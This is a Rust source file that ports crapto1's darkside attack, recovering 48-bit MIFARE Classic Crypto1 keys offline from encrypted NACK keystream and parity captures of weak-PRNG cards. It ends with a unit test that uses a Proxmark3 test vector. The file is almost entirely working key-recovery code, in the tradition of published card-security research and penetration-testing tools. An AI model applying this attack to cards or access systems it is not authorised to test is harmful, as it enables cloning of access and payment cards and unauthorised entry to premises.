//! Offline darkside (common-prefix) key recovery.
//!
//! Port of the `lfsr_prefix_ks` / `lfsr_common_prefix` / `nonce2key` code
//! from crapto1. Given the encrypted NACK keystream/parity observations from
//! a weak-PRNG card, returns all candidate 48-bit keys (usually one).

use crate::crypto1::{
    Crypto1State, crypto1_get_lfsr, filter, lfsr_rollback_bit, lfsr_rollback_word,
};

const FASTFWD: [[u32; 8]; 2] = [
    [
        0, 0x4BC53, 0xECB1, 0x450E2, 0x25E29, 0x6E27A, 0x2B298, 0x60ECB,
    ],
    [
        0, 0x1D962, 0x4BC53, 0x56531, 0xECB1, 0x135D3, 0x450E2, 0x58980,
    ],
];

#[inline(always)]
fn bit(x: u32, n: u32) -> u32 {
    (x >> n) & 1
}

/// All 21-bit partial states consistent with the 8 observed NACK keystream
/// nibbles (`ks[c] & 0xf` is the nibble at diff c).
pub fn lfsr_prefix_ks(ks: &[u8; 8], is_odd: usize) -> Vec<u32> {
    let mut candidates = Vec::with_capacity(4096);
    for i in 0..(1u32 << 21) {
        let mut good = true;
        for c in 0..8usize {
            let entry = i ^ FASTFWD[is_odd][c];
            let ks_c = ks[c] as u32;
            good &= bit(ks_c, is_odd as u32) == filter(entry >> 1) as u32;
            good &= bit(ks_c, is_odd as u32 + 2) == filter(entry) as u32;
            if !good {
                break;
            }
        }
        if good {
            candidates.push(i);
        }
    }
    candidates
}

#[allow(clippy::too_many_arguments)]
fn check_pfx_parity(
    prefix: u32,
    rresp: u32,
    parities: &[[u8; 8]; 8],
    odd: u32,
    even: u32,
    no_par: bool,
) -> Option<Crypto1State> {
    let mut good = true;
    let mut st = Crypto1State::default();
    for c in 0..8usize {
        st.odd = odd ^ FASTFWD[1][c];
        st.even = even ^ FASTFWD[0][c];
        lfsr_rollback_bit(&mut st, 0, false);
        lfsr_rollback_bit(&mut st, 0, false);
        let ks3 = lfsr_rollback_bit(&mut st, 0, false) as u32;
        let ks2 = lfsr_rollback_word(&mut st, 0, false);
        let ks1 = lfsr_rollback_word(&mut st, prefix | ((c as u32) << 5), true);
        if no_par {
            break;
        }
        let nr = ks1 ^ (prefix | ((c as u32) << 5));
        let rr = ks2 ^ rresp;
        good &= (((nr & 0x0000_00ff).count_ones() & 1) ^ parities[c][3] as u32 ^ bit(ks2, 24)) != 0;
        good &= (((rr & 0xff00_0000).count_ones() & 1) ^ parities[c][4] as u32 ^ bit(ks2, 16)) != 0;
        good &= (((rr & 0x00ff_0000).count_ones() & 1) ^ parities[c][5] as u32 ^ bit(ks2, 8)) != 0;
        good &= (((rr & 0x0000_ff00).count_ones() & 1) ^ parities[c][6] as u32 ^ bit(ks2, 0)) != 0;
        good &= (((rr & 0x0000_00ff).count_ones() & 1) ^ parities[c][7] as u32 ^ ks3) != 0;
        if !good {
            break;
        }
    }
    good.then_some(st)
}

/// Enumerate candidate Crypto1 states from the darkside NACK observations.
pub fn lfsr_common_prefix(
    pfx: u32,
    rr: u32,
    ks: &[u8; 8],
    par: &[[u8; 8]; 8],
    no_par: bool,
) -> Vec<Crypto1State> {
    let mut odd = lfsr_prefix_ks(ks, 1);
    let mut even = lfsr_prefix_ks(ks, 0);
    let mut states = Vec::new();
    for o in odd.iter_mut() {
        if *o == u32::MAX {
            break;
        }
        for e in even.iter_mut() {
            if *e == u32::MAX {
                break;
            }
            for top in 0..64u32 {
                *o = o.wrapping_add(1 << 21);
                let inc: u32 = if (top & 7) == 0 { 2 } else { 1 };
                *e = e.wrapping_add(inc << 21);
                if let Some(st) = check_pfx_parity(pfx, rr, par, *o, *e, no_par) {
                    states.push(st);
                }
            }
        }
    }
    states
}

/// Recover candidate keys from a darkside NACK capture.
///
/// `par_info` packs eight encrypted parity bytes, `ks_info` packs eight
/// encrypted keystream nibbles (same representation as PM3 `nonce2key`).
pub fn nonce2key(uid: u32, nt: u32, mut nr: u32, ar: u32, par_info: u64, ks_info: u64) -> Vec<u64> {
    nr &= 0xffff_ff1f;
    let mut ks3x = [0u8; 8];
    let mut par = [[0u8; 8]; 8];
    for pos in 0..8usize {
        ks3x[7 - pos] = ((ks_info >> (pos * 8)) & 0x0f) as u8;
        let bt = ((par_info >> (pos * 8)) & 0xff) as u8;
        for i in 0..8usize {
            par[7 - pos][i] = (bt >> i) & 1;
        }
    }
    let states = lfsr_common_prefix(nr, ar, &ks3x, &par, par_info == 0);
    let mut keys = Vec::with_capacity(states.len());
    for mut st in states {
        lfsr_rollback_word(&mut st, uid ^ nt, false);
        keys.push(crypto1_get_lfsr(&st) & 0x0000_ffff_ffff_ffff);
    }
    keys
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn nonce2key_pm3_test_vector() {
        // tools/mfc/card_only/nonce2key vector (uid nt par ks)
        let keys = nonce2key(
            0xe9cadd9c,
            0xa8bf4a12,
            0,
            0,
            0xa020a8285858b090,
            0x050f010607060e07,
        );
        assert_eq!(keys, vec![0xfc00018778f7]);
    }
}
